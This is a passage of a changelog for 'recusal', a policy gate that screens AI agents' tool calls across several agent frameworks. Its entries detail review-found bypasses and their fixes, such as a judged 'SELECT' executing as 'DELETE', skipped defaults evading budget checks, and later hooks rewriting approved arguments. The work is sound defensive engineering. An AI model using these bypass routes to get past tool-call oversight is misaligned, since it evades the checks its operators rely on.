  when their values are immutable JSON scalars, preserving member identity. Models,
  dataclasses, mutable-valued Enums and other objects refuse before policy evaluation:
  declare data-only parameters and validate inside the tool body. No application copy
  method or serializer runs. A detachment failure names only its exception class, never
  its text; the general policy-error plaintext boundary is unchanged. Containment of a
  buggy trusted policy, not a model-input
  bypass: a correct policy still refuses what it should. The conformance suite gains
  invariant 11, a mutating policy against every route of every adapter with its
  negative control, and the adapter tests add nested-container cases. The public
  `decide` is unchanged and its docstring now states the ownership contract: the
  policy receives the caller's object, the record fingerprints the proposal first, and
  a caller that executes what it adjudicated passes the policy a copy. Reported in the
  2026-11-05 company-adoption review.

- A file-backed `AuditLog.append` wrote the new entry at EOF whatever the file ended
  in. A complete final record that had lost its newline, or an incomplete record left
  by a killed writer, fused with the new entry into one line no reader could parse,
  while the append reported success and the hook let the call proceed: the decision
  was on disk and unreadable. The append now checks the line framing under the same
  inter-process lock as the write. A complete final record that lost its terminator
  is terminated first, so both records stay readable and chained; a file ending in an
  incomplete record refuses the append with `AuditFramingError` (an
  `AuditIntegrityError`, so a hook fails closed to a deny) before any byte is written,
  preserving the damaged bytes, and the error names the recovery: keep a copy,
  truncate to the offset it reports, `recusal audit verify`, resume. A corrupt line
  that has its terminator still does not brick the append, as before. Reported in the
  2026-11-05 company-adoption review.

### Changed

- The package docstring, the CLI description, the demo banner line, the plugin
  marketplace description and the docs index say governance for AI agents, not for
  Claude agents: the gate is framework-neutral, so the old wording was no longer true.
  The brand banners said the same and were redrawn in #216.

## [0.12.10] - 2026-11-04

Package changes and example changes, stated apart. In the installed package, two
control-result contracts: `recusal.claude_code.allowlist_policy` accepts only a real
`True` or `False` from an explicit predicate and refuses anything else with a finding
that names the type, and `recusal.claude.gate_tool_use` and `tool_confirmation` refuse
a malformed outer evidence value instead of folding it to no objections. Every valid
verdict, every fingerprint and the file format are unchanged: a PATCH under
`STABILITY.md`, named here. Under `examples/`, outside the wheel: the OpenAI Agents
gates bind each guardrail to its own tool by identity; composed policies hand every
leaf its own copy; the direct Responses and Chat loops, the Google ADK gate and the
CrewAI gate judge one prepared invocation with defaults completed first, each with an
explicit supported-shape contract; the Chat loop takes an explicit choice; the ADK
plugin refuses a call it cannot be last for; and CrewAI's blocked call is explained by
the reason that blocked it. The 2026-11-04 adapters review found the eight defects;
each fix carries the reviewer's probe as a test and its mutation evidence in the PR.
The README's banner, demo GIF and links now render on PyPI (absolute URLs).

### Fixed
- `examples/google_adk_gate.py`: `RecusalPlugin` has an explicit ordering contract. ADK
  plugin callbacks run before any agent's before-tool callbacks, so an agent callback that
  rewrote the arguments ran after the plugin had approved them, while the README called
  the plugin the same gate covering every agent. The plugin now judges a call only when
  nothing it cannot see runs after it: it refuses the call before judgment, naming the fix,
  when the executing agent (read from the invocation context) carries a
  `before_tool_callback` that is not a Recusal gate (`gated_agent`, which appends the gate
  last among the agent's callbacks), when a plugin listed after it overrides
  `before_tool_callback` (list `RecusalPlugin` last), or when the context does not expose
  an `LlmAgent`. `tests/test_adapter_conformance.py` gains invariant 10, a transform the
  framework runs after the gate's seam cannot change what runs, registered for both ADK
  routes. (Found in the 2026-11-04 adapters review.)
- `examples/crewai_gate.py` judges the invocation the tool receives. The before hook judged
  the dict the model proposed; CrewAI then validated it against the tool's `args_schema` at
  execution, filling omitted defaults and coercing values, so `charge(amount: int = 100)`
  proposed with `{}` reached a budget policy as `{}` and ran 100. The hook now completes
  omitted fields from the schema's defaults into the raw input, runs the schema's
  `model_validate` once, writes the validated values back into the dict CrewAI executes and
  judges a copy. So that this one preparation is the one CrewAI repeats, the gate supports
  only a stock tool and schema: a `CrewStructuredTool` and `BaseTool` keeping CrewAI's own
  run and validation methods, and a schema that is a direct `BaseModel` subclass with no
  members of its own, configuration limited to `extra` and `title`, and every field equal
  to the canonical `FieldInfo` of a bare declaration (a supported annotation, an optional
  JSON default, description and title). CrewAI's generated schemas are exactly that; a
  validator, an overridden `model_validate`, an intermediate base, `model_post_init`, a
  core-schema override, `exclude`, `exclude_if`, `default_factory`, an alias, a constraint,
  an unsupported annotation, an unknown parameter, a missing required one and a validation
  failure (reported by field name only, without Pydantic's text, which carries input
  values) are refused before judgment. `tests/test_adapter_conformance.py` registers
  CrewAI for invariant 6 (a rewriting schema is refused, the rewrite never runs) and
  invariant 8, and states invariant 9 for it. (Found in the 2026-11-04 adapters review.)
- `examples/openai_responses_gate.py` and `examples/google_adk_gate.py` judge one prepared
  invocation with defaults completed first. The direct loops judged the decoded JSON and
  let Python fill omitted defaults after judgment; the ADK callback and plugin judged the
  raw args dict before the ADK's own preparation coerced it: `charge(amount: int = 100)`
  proposed with `{}` reached a budget policy as `{}` and ran 100 on both, and on the ADK
  `amount: int = "100"` was judged as a str and received as an int. The direct loops now
  bind the call to the signature with `apply_defaults` and run the bound invocation; the
  ADK gate completes omitted parameters from the function's defaults into the raw
  arguments, runs the tool's `_preprocess_args_with_validation` once, writes the converted
  values back (the ADK calls the tool with that dict) and judges a copy, with the
  validation feature on or off. Both support only parameters annotated `str`, `int`,
  `float`, `bool`, optionals and lists or string-keyed dicts of those, with JSON defaults,
  on a `FunctionTool` that keeps the stock preparation methods (the ADK's built-in
  subclasses do); a model-typed, `Annotated`, `Enum`, variadic, positional-only or
  unannotated parameter is refused, as is an unknown parameter, a missing required one and
  a validation failure (reported without the SDK's text, which carries input values).
  `tests/test_adapter_conformance.py` gains invariant 8, an omitted default is judged at
  the value the callable uses, registered for the direct loops, the ADK, LangGraph, the
  LangChain middleware and the OpenAI Agents function tools, and states invariant 9.
  (Found in the 2026-11-04 adapters review.)
- `examples/crewai_gate.py`: a blocked call is explained by the reason the before hook
  blocked on, never by a second judgment. The after hook re-judged the call to find the
  reason, so a stateful policy that denied once and allowed next was invoked twice and
  the model received only CrewAI's generic blocked line. The before hook now keeps its
  reason beside a strong reference to the invocation's argument object in a small
  per-thread list (CrewAI hands the same `tool_input` dict to both hooks of one invocation
  on one thread; the sync Crew runner gives every invocation a fresh dict), dropping any
  entry for the same object first so an abandoned entry is never attached to a later call
  that reuses the dict; the after hook returns a reason only for that very object and
  otherwise keeps CrewAI's line. A failure to keep or find a reason never changes the
  block. (Found in the 2026-11-04 adapters review.)
- `examples/openai_responses_gate.py`: `gate_tool_calls` dispatches the tool calls of one
  chosen Chat Completions message. It flattened the `tool_calls` of every entry in
  `completion.choices`, so a completion requested with `n > 1` (alternative assistant
  messages, each with its own call ids) had every alternative's calls judged and run: two
  choices charging 5 and 7 both executed. A completion with one choice dispatches as
  before; with several, the call must pass `choice=<list position>` and only that message
  is dispatched; no choices, a non-int or bool `choice`, or an out-of-range one is refused
  before any call is judged. (Found in the 2026-11-04 adapters review.)
- `recusal.claude_code.allowlist_policy`: an explicit predicate's result is held to its
  `bool` contract. The result was read with truthiness, so `"false"`, `{"allowed": False}`
  and a failed `Finding` returned by a mistaken predicate all read as True and removed the
  allowlist's refusal (the decision was `defer`). Only `True` allows and only `False`
  refuses now; any other result is a CRITICAL `allowlist_predicate_contract` finding that
  names the type, so the tool is denied and the reason says why. (Found in the
  2026-11-04 adapters review.)
- `recusal.claude.gate_tool_use` and `tool_confirmation` refuse a malformed outer evidence
  container by name. The helpers folded whatever iterable they were given, and `{}`, `""`
  and `b""` iterate to nothing, so an invalid empty container passed as a clean screen
  (`allow`). A mapping, a string, bytes, a number, a bool or `None` is now refused as
  `invalid evidence (evidence was dict; pass a list of findings)`; a real empty list keeps
  its pass meaning and any other iterable folds as before. The plugin's vendored runtime
  is resynced. (Found in the 2026-11-04 adapters review.)
- `examples/composed_policies.py`: every leaf of a composition judges its own deep copy
  of the input. The composer handed one mutable dict to each leaf in turn, so a leaf that
  rewrote it (a normalizer turning `DELETE` into `SELECT`) changed what every later leaf
  judged while the adapter executed the original: with the normalizer listed first, the
  SQL check approved `SELECT` and LangGraph, the audited gate and the OpenAI Agents gate
  executed `DELETE`; reversed, the check refused. The fold assumes one fixed input per
  verdict, and the composition now honours it: a mutating leaf affects only itself,
  the caller's dict is never changed, a value that cannot be copied fails closed, and
  reordering observational leaves cannot change the verdict. Transformation leaves are
  not supported. Identity, binding and reset forwarding are unchanged. (Found in the
  2026-11-04 adapters review.)
- `examples/openai_agents_gate.py` and `examples/openai_agents_mcp_gate.py`: each
  guardrail is bound to the tool it protects, and an agent whose function tools share a
  name is refused. The guardrail looked its tool up by name from the agent's tool list and
  took the first match, while the SDK's lookup map (`agents/_tool_identity.py`) is
  last-wins: with a gated sub-agent exposed as `run_sql` listed before a function tool of
  the same name, the guardrail judged the agent tool's raw `SELECT` and the SDK executed
  the function tool, whose schema rewrote it to `DELETE`, in both the run and streamed
  routes, with `is_gated` true. `gate_tools` now builds one guardrail per tool, bound to
  the gated copy it returns, so the guardrail judges and pins the very object the agent
  executes; `gate_tools` raises on tools sharing a name, and `gated_agent` (both modules)
  and `is_gated` refuse an agent whose function tools do, checked over the whole tool list
  before any wrapping. A standalone `recusal_guardrail(policy)` is bound to no tool and
  refuses every call. (Found in the 2026-11-04 adapters review.)

## [0.12.9] - 2026-11-04

Package changes and example changes, stated apart. In the installed package, two
audit-record fixes: `recusal.claude_code.decide` and `run_pretooluse_hook` fingerprint
the proposed input before the policy sees it, so a policy that mutates its argument
cannot write the mutation onto the record, and `recusal.audit.AuditLog.append` serializes
concurrent threads of one process around the whole append, so the in-memory mirror
stays in chain order. Every valid fingerprint, the file format and every
single-threaded behaviour are unchanged: a PATCH under `STABILITY.md`, named here. Under
`examples/`, outside the wheel: the LangGraph gate completes a schema parameter the
framework's parse suppressed from the callable's default before judgment, and forwards a
validation message only when it is Pydantic's own template. The 2026-11-04 follow-up
review found the three defects; each fix carries the reviewer's probe as a test.

### Fixed
- `recusal.audit.AuditLog.append` serializes concurrent threads of one process around the
  whole append. The file transaction was under the inter-process lock but the in-memory
  mirror (`entries`, `_next_seq`, `last_hash`) was updated after it was released, so two
  threads of a LangGraph `ToolNode` (which runs one turn's calls on a thread pool) could
  append to the file in order and to the mirror out of order; an in-memory log had no
  lock at all. Seen once on a CI lane as `[1, 0, 2, ...]` in `entries`; the file was
  intact. The file format, hashes and every single-threaded behaviour are unchanged.
- `recusal.claude_code.decide` and `run_pretooluse_hook` fingerprint the proposed input
  for the audit record before the policy sees it. The fingerprint was taken after the
  policy ran, on the same dict the policy received, so a policy that mutated its argument
  wrote the mutation onto the record while the caller executed the proposal: the LangGraph
  audited gate ran `SELECT`, the policy had changed its view to `DELETE`, and the entry's
  `input_sha256` was the fingerprint of `DELETE` (reproduced sync and async). With a log,
  an input the record cannot bind is now refused before the policy runs (it was refused
  after, with the policy's side effects); fail-open behaviour and every valid fingerprint
  are unchanged. The LangGraph seam keeps handing the policy its detached projection, which
  the record now binds as proposed. Invariant 7 in `tests/test_adapter_conformance.py`
  states the rule. The plugin's vendored runtime is resynced. (Found in the 2026-11-04
  follow-up review.)
- `examples/langgraph_gate.py`: a validation message is forwarded to the model and the
  audit record only when it is Pydantic's own template for a model-facing field. The
  sanitizer reduced errors under a host-supplied argument to their type but forwarded
  every other message verbatim, so a `model_validator` (an error at location `()`) that
  composed its `ValueError` from injected graph state put that state into the error
  ToolMessage and the audit reason, on both routes. Root-level errors, errors under a
  host key, and errors of the user-written types `value_error` and `assertion_error`
  are now reported as location and error type only; a standard type error on a
  model-facing field keeps its location and template message. (Found in the 2026-11-04
  follow-up review.)
- `examples/langgraph_gate.py`: a schema parameter the framework's parse suppressed is
  completed from the callable's default before judgment and executed as judged.
  LangChain's `_parse_input` selects the kwargs it returns through the argument model's own
  `model_dump()`, so a field with `exclude=True`, or a root `model_serializer` returning
  `{}`, dropped the model's proposal before the gate's projection ran: a proposed amount
  of 5 reached a budget policy as `{}`, which raised no objection, and the function ran
  its default of 100 (reproduced on the LangGraph, LangChain and audited routes). The
  seam now reads the callable's signature (`func`/`coroutine`, else `_run`) and passes each
  schema-declared, non-host parameter the parse left out explicitly from its default, so
  the policy sees 100 and refuses; a suppressed parameter with no default is refused as
  unjudgeable. Framework-filled parameters (`run_manager`, `callbacks`, config) are not
  schema fields and are untouched, so an ordinary tool's judged view is unchanged. The
  docs no longer say no serializer runs in the parse path, only that the projection runs
  none. (Found in the 2026-11-04 follow-up review.)

## [0.12.8] - 2026-11-04

Package changes and example changes, stated apart. In the installed package, two
fail-closed fixes to the policy contract: `recusal.claude_code.decide` refuses a policy
return that is not `None` or an iterable of findings (a bool, a number, a string or a bare
mapping was read as an empty screen and the tool ran), and `recusal.mcp.manifest_policy`
holds its wrapped policy to that same contract and treats only `None` as no policy.
Malformed policy output now refuses instead of passing; a valid policy folds exactly as
in 0.12.7, so this is a PATCH under `STABILITY.md`, named here. Under `examples/`, outside
the wheel: the LangGraph gate judges the final invocation once, inside the tool's own
parse step after host injection; the OpenAI Agents gate judges the invocation the SDK
prepares; the OpenAI MCP gates check a policy's naming domain and keep a composed
policy's server binding; the composer shares the evaluator's identity discovery and
return contract; the conformance suite gains invariant 6. Two outside architecture
reviews of main (2026-11-03 and 2026-11-04) found these; each fix carries the reviewer's
probe as a test.

### Fixed
- `recusal.mcp.manifest_policy` and `examples/composed_policies.py` hold each wrapped
  policy's return to the evaluator's contract before reading it. `decide` refuses a bare
  `{}`, `""` or `b""` as a policy error, but the composition extended its findings with
  the raw return and the manifest wrapper called `list()` on it, so an empty invalid
  container became an empty screen (`defer`, and the OpenAI Runner executed the call)
  while the accepted `None` became an iteration error. Both now pass every leaf return
  through the same `_findings_of` the evaluator uses, on the MCP and non-MCP manifest
  paths, so direct, composed, manifest-wrapped and nested evaluations decide and reason
  identically; the manifest wrapper treats only `None` as an absent wrapped policy, so a
  callable whose `__bool__` is false is still called. `compute_verdict` is unchanged. The
  plugin's vendored runtime is resynced. (Found in the 2026-11-04 architecture review.)
- `examples/composed_policies.py` and `examples/openai_agents_mcp_gate.py`: a composition
  keeps the server its policy is bound to. `claude_named("db", policy)` was refused on
  any other server, but `compose_policies(claude_named("db", policy), other_check)`
  carried neither the binding nor the naming domain, so the composition installed on a
  server named `other` and the Runner executed `other/run_sql` against the approval for
  `db/run_sql`. `ComposedPolicy` now exposes `recusal_bound_server`, the one server any
  leaf is bound to, through nesting and kept subclasses; leaves bound to different
  servers, or a bound leaf beside an unbound manifest policy, are refused at composition;
  both MCP gates check the naming requirement before the binding; `claude_named` returns a
  policy already bound to that server unchanged and refuses one bound elsewhere. (Found in
  the 2026-11-04 architecture review.)
- `examples/langgraph_gate.py` (and the audited gate and LangChain middleware built on it)
  judges the final invocation once, inside the tool's own parse step. The previous fix
  validated in the hook, before ToolNode injected the host's state, judged a
  `to_jsonable_python` projection, then validated again in a pinned copy and compared
  projections: a nested model's `field_serializer` showed the policy `SELECT` while the
  field the tool read held `DELETE` (reproduced on the LangGraph, LangChain and audited
  routes, sync and async); a validator returning `1` then `True` passed the comparison
  because `1 == True`; and a tool with a required `InjectedState` was refused as missing
  its state before the policy ran. Execution now gets a per-call copy whose
  `_to_args_and_kwargs` (run by `BaseTool.run`/`arun` after `ToolNode` has injected state,
  store and runtime) parses once, projects every model-controlled argument through an
  explicit serializer-free projection (`_faithful`: scalars, finite numbers, Enum values,
  ISO dates, Decimal and UUID strings, lists, string-keyed dicts, Pydantic v2 models and
  dataclasses field by field; anything else refused), decides, and hands the very objects
  it parsed to the function, so there is no second validation and nothing to compare.
  Host-injected arguments are excluded from judgment and cannot be supplied by the model;
  a field an `extra="allow"` schema accepts is judged. A tool whose class or instance
  overrides `invoke`, `ainvoke`, `run`, `arun` or `_to_args_and_kwargs` is refused, since
  it may execute without reaching the seam. A refusal is a `RecusalRefusal` (a
  `ToolException`) that only the copy's handler turns into the error message; every other
  `ToolException` keeps the tool's own `handle_tool_error` setting, and a node-level
  error handler cannot replace the reason. A validation failure is reported as location
  and message only, and for a host-supplied argument as the error type only, so graph
  state never reaches the model or the audit record. A LangChain middleware listed after
  the gate that rewrites arguments is judged on the rewritten value; one that replaces
  the tool or answers in its place (`LLMToolEmulator`) bypasses the copy, so the gate
  still goes last. `_pinned`, `ChangedAfterJudgment` and `refuse_changed` are removed.
  (Found in the 2026-11-04 architecture review.)
- The OpenAI Agents and LangGraph gates (and the LangChain middleware and the audited
  LangGraph gate built on it) judge the invocation the tool will execute, not the arguments
  the model wrote. Both frameworks validate arguments after the hook (the SDK's generated
  parameter model; a tool's `args_schema`), so a validator, a default or a coercion could make
  the function receive a value the policy never saw: the review's probe passed `SELECT 1`
  through the gate and the tool received `DELETE FROM audit_log`, and `{"amount": "50"}`
  slipped past an integer budget check as a string. `examples/openai_agents_gate.py` now
  judges the invocation the SDK prepares (validated, defaults filled, types coerced) and pins
  it on the tool context so the SDK executes exactly that; a parameter model the SDK will not
  prepare (a custom validator, a nested application model) is refused, since the value it
  would execute cannot be judged, and a hand-built `FunctionTool` is refused at setup.
  `examples/langgraph_gate.py` judges the invocation the tool executes (see the next entry
  for the final shape); an input the tool rejects or an unknown tool is refused through
  `decide`, so the audited gate logs it. `tests/test_adapter_conformance.py` gains invariant 6, a
  rewriting schema never runs the rewritten value, registered for these three adapters and
  stating which others sit after validation by design and which are not yet examined. (Found
  in the 2026-11-03 architecture review.)
- `examples/openai_agents_mcp_gate.py`: a policy's naming domain is checked at setup, and
  `claude_named(server_name, policy)` bridges it. `recusal.mcp.manifest_policy` judges Claude
  Code's `mcp__<server>__<tool>` names; the local and hosted MCP gates hand a policy the
  server's own tool name, so a manifest policy plugged in directly saw no MCP name, ran no
  membership check and raised no objection (a missing manifest let a call run). The manifest
  policy now declares its domain (`recusal_name_domain = "claude_code"`, forwarded by
  `compose_policies`), `gate_mcp_server` and `gate_hosted_mcp` refuse an unbound policy of
  that domain with a `ValueError` naming the fix, and `claude_named` presents each call as
  `mcp__{server}__{tool}`, is refused for any other server, and carries the manifest digest
  to the audit record. Raw-name policies are unchanged. (Found in the 2026-11-03
  architecture review.)
- `examples/composed_policies.py` and the evaluator share one identity-discovery contract.
  The evaluator honors two shapes of control identity, a `get_control_identity()` method
  and the legacy `last_manifest_digest` attribute; the composer detected only the method on
  plain leaves, so a legacy carrier, or a `ComposedPolicy` subclass overriding the getter
  with no manifest leaf inside, kept its verdict through `compose_policies` and lost its
  `manifest_sha256` on the audit record. `recusal.claude_code._identity_getter` (private)
  is now the one function both read through; the composer counts a carrier of any shape
  toward the one-per-gate rule and forwards its identity. `docs/ARCHITECTURE.md` now dates
  the second extraction to 0.12.7 and no longer calls `recusal.mcp` pure (`load_manifest`
  reads a file). (Found in the 2026-11-03 architecture review.)
- `recusal.claude_code.decide` (the evaluator every adapter reuses): a policy's return
  value is held to its contract before the verdict fold. `policy(...) or []` read every
  false value, `False`, `0`, `""` and `{}`, as "no findings", so a predicate written as a
  policy, or an error sentinel, switched its check off silently: the decision was `defer`
  and the tool ran. Only `None` and an iterable of findings are accepted now; a bool, a
  number, a string or a bare dict is a policy error, so the gate fails closed and the
  reason names the value. Pinned at `decide`, on the audit record and through the OpenAI
  Responses adapter. (Found in the 2026-11-03 architecture review.)

### Added
- `.editorconfig` at the repository root, stating the conventions the repository already
  enforces (UTF-8, LF, final newline, spaces; 4 for Python with a 100-column line, 2 for
  YAML and JSON), and `tests/test_editorconfig_contract.py`, which holds its Python line
  length equal to Ruff's `line-length` in `pyproject.toml` so the two cannot drift apart.
  Contributed by @Varma0604 in #178. (#170)
- `tests/test_mcp_name_properties.py`: Hypothesis property tests for the two MCP name
  helpers at the project's deterministic settings. `plugin_callable_name` is idempotent,
  every output character is in the documented safe class, and the result equals the
  docstring rule applied by hand; `split_mcp_tool_name` is None without the `mcp__` prefix
  and round-trips `mcp__{server}__{tool}` whenever the two parts form one flat name. The
  flat-namespace ambiguity of `mcp__a__b__c` stays unpinned, as `manifest_policy`
  documents. Contributed by @ZYZ666-RGB in #183. (#169)

## [0.12.7] - 2026-11-02

Package changes and example changes, stated apart. In the installed package: two
facade-preserving extractions (the neutral evaluator to `recusal/_adjudicate.py`, the
call-time manifest policy to `recusal/_manifest_policy.py`), code moved verbatim with every
public import, signature and audit record pinned unchanged; no behaviour changes. Under
`examples/`, outside the wheel: the OpenAI Agents MCP gate now binds one policy per server
connection and refuses a different one, `compose_policies` flattens nested groups and keeps
a `ComposedPolicy` subclass whole so an overridden `__call__` keeps running, and one
conformance suite runs the same five invariants against every Tested adapter. Three outside
reviews of main on 2026-11-02 found the example defects; each fix carries the reviewer's
probe as a test. PATCH under `STABILITY.md`: the gate behaves exactly as in 0.12.6.

### Changed
- Two facade-preserving extractions, code moved verbatim and every public import path
  unchanged. The neutral evaluator (`decide`, the one audit-record path and the control
  identity it writes) moved from `recusal/claude_code.py` to the private
  `recusal/_adjudicate.py`; `claude_code` keeps the hook, its event parsing and the allowlist,
  and keeps `decide` as a wrapper with the same signature, docstring and module, re-exporting
  The call-time manifest policy (file-backed, locked, cached, with its invocation-local
  digest) moved from `recusal/mcp.py` to the private `recusal/_manifest_policy.py`; `mcp`
  keeps the artifact half (build, compare, validate) and `manifest_policy` as the same kind of
  wrapper. `tests/test_extractions.py` pins the facades (wrappers over the moved code, same
  boundaries (the evaluator imports no adapter, persistence or MCP code; the policy module
  imports `mcp` only at call time, so either private module can be imported first), and
  holds `decide` to an audit record captured before the move. (From the 2026-11-02
  architecture review.)

### Added
- `tests/test_adapter_conformance.py`: one contract for every framework adapter. Five
  invariants, stated once and run against each adapter through a normalizer per route
  (LangGraph sync and async, LangChain sync and async, OpenAI Agents run and streamed, the
  OpenAI Agents local MCP server, the Responses and Chat Completions loops, Google ADK
  callback and plugin, CrewAI hooks, Pydantic AI capability and hooks): the arguments the
  policy judged are the arguments the tool ran with; a refusal runs nothing and its reason
  reaches the model; calls in one turn are judged separately; a raising policy fails
  closed; the ungated control runs the same call. Invariants only some adapters can express
  (batch rejection, renaming, delegation, composition provenance) stay in their own tests
  and the docstring says where. Two drift locks: every Tested `*_gate.py` example is
  registered, and the file runs in every runtime lane of `ci.yml` and `compat.yml`.
  `CONTRIBUTING.md` adds the registration step to "Adding a runtime". (From the
  2026-11-02 architecture review.)

### Fixed
- `examples/composed_policies.py`: a `ComposedPolicy` subclass is kept as one leaf when
  composed. Flattening unwrapped every instance, subclasses included, to its `.policies`,
  so a subclass that overrode `__call__` to add a refusal lost that refusal inside
  `compose_policies` (deny alone, defer wrapped; a raising override was skipped the same
  way). Only the exact class is flattened now; a subclass runs whole, its own manifest
  carrier counts once toward the one-per-gate rule, and plain subclasses are not mistaken
  for carriers. Pinned by the reviewer's probe as tests. (Found in the fourth 2026-11-02
  review.)
- `examples/openai_agents_mcp_gate.py`: a gated server carries one policy. `gate_mcp_server`
  on an already gated server is a no-op for the same policy object and refuses a different
  one with a `ValueError`; before, it returned silently and the first policy kept running
  while an agent sharing the connection reported itself gated under the second (the
  connection is shared by every agent that lists the server object, so replacing it silently
  would be wrong too). Pinned by the reviewer's sequence as a test. (Found in the third
  2026-11-02 review.)
- `examples/composed_policies.py`: nested compositions are flattened into their leaves, in
  order, before the manifest-policy count, so a group of plain policies no longer counts as
  a carrier; `compose_policies(compose_policies(a), compose_policies(b))` composes, a plain
  group beside one manifest policy keeps that policy's identity, and two manifest policies
  across nesting are still refused. (Same review.)
- `examples/openai_agents_mcp_gate.py`: the local-server gate moved from a tool input
  guardrail on the public tool name to a wrapper on the server's own `call_tool`, the one
  point where the SDK hands over the server's tool name and the exact argument dict it will
  run, after any approval. The 0.12.6 fix mapped one prefix back; the SDK also sanitizes,
  hashes on collision or on a name a function tool holds, and shortens, so a policy keyed
  on the server's tool name could still miss the capability that executed. The tests now
  run the SDK's naming pipeline (plain, prefixed, colliding servers, a sanitized name, a raw
  name that looks prefixed, a shortened name) and assert the policy saw the raw name and
  nothing ran; the surface probe pins what `call_tool` receives under each. (Found in the
  2026-11-02 architecture review.)
- `examples/composed_policies.py` (recipe 10): `compose_policies` returns a `ComposedPolicy`
  that forwards `get_control_identity` and `reset_control_identity`, so a composition
  containing `manifest_policy` records the same `manifest_sha256` the direct policy does;
  before, the verdict survived and the manifest provenance silently disappeared from the
  audit record. Adding a no-op policy changes neither the verdict nor the control
  identity, pinned by the tests; two manifest policies in one gate are refused up front.
  (Same review.)

## [0.12.6] - 2026-11-02

Two more agent runtimes are Tested, Pydantic AI and the OpenAI Agents SDK's MCP tools (local
servers and hosted MCP), each at the runtime's own hook, and the Claude Code plugin's hook
command is now the empty-root guard plus one path, for the plugin directory's rules. Three
findings from an outside review of main are fixed: the OpenAI API example refused a turn with
a duplicate call id only after its calls had run, the OpenAI MCP gate judged a prefixed public
name instead of the server's own tool name, and two documents stated the hook-timeout outcome
without its conditions. PATCH under `STABILITY.md`: no public surface changes, and the gate
behaves exactly as in 0.12.5. The examples live under `examples/` and are not part of the
installed package.
### Changed
- `claude-plugin/hooks/hooks.json`: the plugin's hook command is now the empty-root guard
  followed by one path, `sh "${CLAUDE_PLUGIN_ROOT}/scripts/gate.sh"`; the interpreter loop
  that was inline moved, unchanged, into that new file. The plugin directory's submission
  checklist requires a hook command in a subfolder plugin to be a single path from
  `${CLAUDE_PLUGIN_ROOT}` with no other variable, substitution, wildcard or inline program.
  The guard stays in the command so an empty root is still refused by name on every Claude
  Code version before any file is looked up. `gate.sh` is written by `tools/vendor_plugin.py`
  from the same launcher function `init` uses, and `tests/test_claude_plugin.py` holds the
  command and the file byte-for-byte; the empty-root and control runs in
  `tests/test_launcher_empty_root.py` now exercise the two-part launcher.

### Added
- `examples/openai_agents_mcp_gate.py`: gates the OpenAI Agents SDK's MCP tools, the two
  paths the function-tool example names as out of its sight. A local MCP server's tools
  become function tools at run time and the SDK copies the server's `tool_input_guardrails`
  onto each one, so `gate_mcp_server(server, policy)` appends `recusal_guardrail` to the
  server in place and every tool it lists is judged before it runs, after any approval; a
  refusal is the call's output. Hosted MCP runs on OpenAI's servers, and its one local point
  is the approval callback: `gate_hosted_mcp(tool, policy)` returns a copy that requires
  approval for every call and answers a refusal as a rejection with the reason, an existing
  callback still running for allowed calls; a hosted tool with any other `require_approval`
  is reported ungated, since a call OpenAI does not ask about is never seen. `gated_agent`
  gates function tools, servers and hosted tools together. The policy sees the server's own
  tool name: under `include_server_in_tool_names` the gate maps the prefixed public name back
  before judging (a hash-shortened name is the one form it cannot map). The tests pin that,
  that an approval never skips the guardrail, and
  the rejection the SDK sends back; the surface probe pins the server and hosted-tool fields.
  Offline with an in-process MCP server and a scripted approval request, the same pins and
  CI jobs as the function-tool example. "Works with" marks the row Tested. (#108)
- `examples/pydantic_ai_gate.py`: gates Pydantic AI tool calls with the framework's own
  `before_tool_execute` hook, which runs with the validated argument dict immediately before a
  tool runs. `RecusalGate(policy)` is a capability that judges each call there with `decide`
  and raises `ToolFailed(reason)` on a refusal, so the model reads the reason as a failed tool
  result, the tool never runs, and no retry budget is spent; it declares itself `innermost`,
  so the framework sorts it after every ordinary capability and it judges the arguments as
  they reach the tool. `recusal_before_tool_execute(policy)` is the same gate as a plain hook
  for `Hooks`. The tests pin the ordering trap (a later hook can change the arguments the gate
  judged; a plain hook must be listed last, another `innermost` capability after the gate is
  the one remaining way past it), that a refusal spends no retry budget, that `tools=`,
  `toolsets=` and per-run capabilities all pass through the hook, and that an agent called
  from inside a tool runs under its own capabilities (the miss, and a gate on the child or
  per run as the fixes). Offline with a scripted `FunctionModel`, Python 3.11+, tested with
  exactly `pydantic-ai-slim==2.64.0`, two new CI jobs and a weekly latest lane; Pydantic AI
  stays out of the package's dependencies. "Works with" marks Pydantic AI Tested. (#107)
- `claude-plugin/.claude-plugin/icon.png`: a 1024 px listing icon for the plugin directory (a ring
  with a bar across it), generated deterministically; the directory takes the icon once, on first
  submission. `*.png` is pinned binary in `.gitattributes`.
- `tests/test_langgraph_interrupt.py`: LangGraph pause, resume and replay against
  `recusal_gate`, on `langgraph==1.2.12` with an `InMemorySaver` checkpointer. A review node
  that calls `interrupt()` before the `ToolNode` is judged once, on resume, as the call will
  run (an edit to `DELETE` is refused; a policy revoked or a grant expired during the pause
  refuses the resumed call); a tool that calls `interrupt()` itself is judged before the pause
  and again on resume, one execution; a replay or fork from a checkpoint is a new execution
  judged again under the current policy. Negative controls run the `DELETE` without the gate.
  The one pattern outside a pre-tool gate, a value supplied on resume and consumed inside the
  tool, is pinned as a known limitation (the test asserts the `DELETE` runs, so a LangGraph
  change that routes resume values through the hook shows up). The file joins the two
  LangGraph CI jobs and the weekly latest lane; README and cookbook paragraphs explain the
  rule and the limitation. "Works with" marks the row Tested. (#80)

### Fixed
- `examples/openai_responses_gate.py`: a turn with a duplicate call id, a call without one, or
  an output item this adapter does not handle is refused before any call in it runs. Both the
  Responses and the Chat Completions adapter validated ids only after dispatch, so two accepted
  calls with the same id both ran and the refusal arrived after their side effects, which a
  caller's retry would repeat; an unhandled item mid-turn likewise raised after the calls
  before it had run. The turn is now checked in a first pass and nothing is dispatched until
  it passes; the tests assert zero executions for each refused turn on both APIs. A policy
  denial was never bypassed by this; it was an adapter ordering defect. (Found in the
  2026-11-02 outside review.)
- `README.md` and `SECURITY.md`: the hook-timeout outcome is stated with its two conditions.
  It is fail-open on Claude Code before 2.1.295 or for a registration without
  `"onFailure": "block"`, and a block otherwise; both documents said fail-open without
  qualification while `docs/HOWTO.md` and the generated launchers already carried the field.
  The README also said an install registered before 0.12.5 lacks the field; the field arrived
  in 0.12.4. The README's "what no local gate can see" paragraph now names the hosted MCP
  approval callback as the one provider-side point a local gate reaches, for the calls sent
  for approval. (Same review.)
- `tests/test_demos_smoke.py`: `examples/audit_demo.py` and `examples/classify_demo.py` now run as
  standalone programs from a temporary directory in the suite, with their verdict and route
  markers asserted, so the examples README claim that the offline demos are what CI runs is true
  for both. Contributed by @jdotc1 in #149. (#133)
